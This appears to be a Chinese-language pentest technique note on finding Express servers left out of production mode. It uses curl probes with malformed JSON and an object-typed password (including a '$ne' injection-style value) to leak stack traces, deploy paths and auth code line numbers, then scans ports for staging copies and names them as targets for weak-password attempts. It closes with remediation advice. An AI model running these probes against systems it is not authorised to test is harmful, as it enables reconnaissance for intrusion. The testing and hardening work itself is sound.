# Express 生产模式未关闭 → 默认错误页泄露部署根与认证实现坐标

## 前置条件
- 目标是 Express（响应头 `X-Powered-By: Express`；常见 `ETag` 与 `Content-Security-Policy: default-src 'none'` 默认页特征）。
- 已知或可猜登录入口（`/login`、`/api/login`、`/api/auth/login`）。
- `curl -sk --noproxy '*'` 直连；mitm 代理会改写响应体，是这类判定的头号假阴性。
- 同一份代码常在生产与 staging 两个端口各部署一份，可分别命中（见第三节）。

## 一、两发定性

### 1) 畸形 JSON → body-parser 解析异常（证明全局中间件链 + 部署根）
```bash
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/json' \
  --data-binary '{"password":' "https://<目标>/api/login"
```
期望：
```
HTTP/1.1 400 Bad Request   Content-Length: ~950
SyntaxError: Unexpected end of JSON input
    at parse (/root/<app>/node_modules/body-parser/lib/types/json.js:92:19)
    at /root/<app>/node_modules/body-parser/lib/read.js:128:18
    at invokeCallback (/root/<app>/node_modules/raw-body/index.js:238:16)
```
价值：一次性拿到 **部署绝对根目录**、body-parser / raw-body 的**精确版本区间**、以及 body-parser 是否全局挂在会话中间件之前。

### 2) `password` 传对象 → 认证实现行号（证明口令摘要方式与入参无类型校验）
```bash
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/json' \
  --data-binary '{"password":{"$ne":null}}' "https://<目标>/login"
```
期望：
```
HTTP/1.1 500 Internal Server Error   Content-Length: ~1190
TypeError [ERR_INVALID_ARG_TYPE]: The "data" argument must be of type string ...
    at Hash.update (node:internal/crypto/hash:140:11)
    at /root/<app>/server.js:255:44
    at session (/root/<app>/node_modules/express-session/index.js:494:7)
```
同族触发面（证明不是单点）：`{"password":["a","b"]}` → 500（`Received an instance of Array`）、`{"password":true}`、`{"password":1}` 均落在同一 `server.js:NNN` 行。

## 二、必做的正负对照（这是判「未关生产模式」的唯一依据）
| 请求 | 期望 | 说明 |
|---|---|---|
| `GET /health` 或 `GET /` | 200，**无 stack** | 正对照：正常路径不输出 |
| `POST /login` 正常字符串口令 | 302 `/login?err=1`，**无 stack** | 正对照：认证判败路径不输出 |
| 畸形 JSON / 对象型 password | 400/500 + **绝对路径 + node_modules 行号** | 错误路径才输出 ⇒ NODE_ENV≠production |

生产模式下 Express 只回 `Bad Request` / `Internal Server Error` 纯文本，**不含** `/root/...` 与 `node_modules/*.js:行号`。

## 三、多实例判读：同一份代码的 staging 副本（本次新增的决定性手法）

对同一 IP 做端口普查（443/8443/8444/3000/4000…），把每个端口的两发回包长度与堆栈坐标记下来：

| 判别项 | 生产实例（443） | staging 副本（8444） |
|---|---|---|
| 畸形 JSON | 400 / 959B | 400 / 999B |
| password 传对象 | 500 / 1197B | 500 / 1269B |
| 部署根 | `/root/<app>/` | `/root/<app>-staging/` |
| 认证实现行号 | `server.js:255:44` | `server.js:292:44` |
| 登录页 / `/health` / `/api/login` body md5 | 与另一端口逐字节相同 | 同左 |

结论：
- **body md5 相同** ⇒ 同源代码 clone（不是两套产品）。
- **长度不同 + 绝对路径不同 + server.js 行号不同** ⇒ 两个独立部署（prod 与 staging），不是同一进程的另一端口。
- staging 副本通常鉴权/加固更松，是后续弱口令验证与版本反推的首选落点。
- 畸形 JSON 若在所有业务路径（`/api/users`、`/settings`、`/app/x`、`/vendor/x`、`/dashboard`）都返回同一长度同一堆栈，说明 body-parser 全局挂载、早于 auth 与 404 处理器 ⇒ 攻击面覆盖全站而非单端点。

## 四、拿到这些信息之后能干什么（以及不能干什么）
- **能**：反推 `package-lock` 时代与 Node 主版本 → 匹配 body-parser / express-session 的公开 CVE 区间；确定应用以什么身份运行（`/root/...` ⇒ root 直跑，不是容器低权用户）；定位认证实现（`Hash.update` 出现在比较前 ⇒ 单次摘要而非 bcrypt/argon2，且入参无类型校验）。
- **不能**：把 500 本身当鉴权绕过。本例 `password:null` 反而走正常判败分支（302），说明 null 被 body-parser 当缺省，对象型才会崩。
- **不夸大**：泄露的是路径与坐标，不是源码内容；要取 `server.js`/`.env` 仍需另一个文件读原语（`/server.js`、`/package.json`、`/.env` 常见 404/短壳）。

## 五、证伪条件
同一畸形 JSON / 对象型 password 请求返回不含绝对路径的通用错误页（只有 `Bad Request` / `Internal Server Error`，无 `/root/...`、无 `node_modules` 行号）⇒ 结论不成立。

## 六、修复
- 生产环境显式 `NODE_ENV=production`，并挂自定义 error handler 只回统一 JSON；
- 口令入口做类型校验（`typeof password === 'string'`）后再进 `Hash.update`；
- 用 bcrypt/argon2 逐用户慢哈希替换单次 `crypto.createHash`。

## 七、证据锚点
- 实例 A（生产 443）：2026-11-12 20:46–21:05 UTC，curl 8.x，400/959B、500/1197B、数组型 500/1196B、login.html 基线，全部 `--noproxy '*'` 直连。
- 实例 B（staging 8444）：2026-11-13，同机 curl 8.x，400/999B、500/1269B，同族 5 条业务路径全部 400/999B；`/health` 200/11B、`/login` 200/2213B、正常错口令 302 均无堆栈。